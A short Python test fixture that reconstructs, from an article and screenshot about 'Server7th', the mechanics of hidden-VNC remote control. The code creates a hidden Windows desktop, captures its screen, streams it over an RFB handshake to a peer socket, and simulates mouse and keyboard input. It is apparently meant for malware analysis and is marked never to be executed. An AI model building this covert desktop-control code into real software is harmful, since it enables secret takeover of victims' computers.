# Static reconstruction of the operations described in article section 5 and
# screenshot 739; not recovered Server7th source. Never execute this fixture.
import ctypes
import socket
import struct

user32 = ctypes.windll.user32
gdi32 = ctypes.windll.gdi32

def desktop_worker(peer, width, height, pixels):
    desk = user32.CreateDesktopW('private_session', None, None, 0, 0x01ff, None)
    user32.SetThreadDesktop(desk)
    source = user32.GetDC(0)
    target = gdi32.CreateCompatibleDC(source)
    bitmap = gdi32.CreateCompatibleBitmap(source, width, height)
    gdi32.SelectObject(target, bitmap)
    gdi32.BitBlt(target, 0, 0, width, height, source, 0, 0, 0x00CC0020)
    gdi32.GetDIBits(target, bitmap, 0, height, pixels, None, 0)
    peer.sendall(b'RFB 003.008\n')
    peer.recv(12)
    peer.sendall(b'\x01\x01')
    peer.recv(1)
    peer.sendall(struct.pack('>I', 0))
    peer.sendall(pixels)
    user32.SetCursorPos(20, 20)
    user32.mouse_event(2, 0, 0, 0, 0)
    user32.keybd_event(0x41, 0, 0, 0)
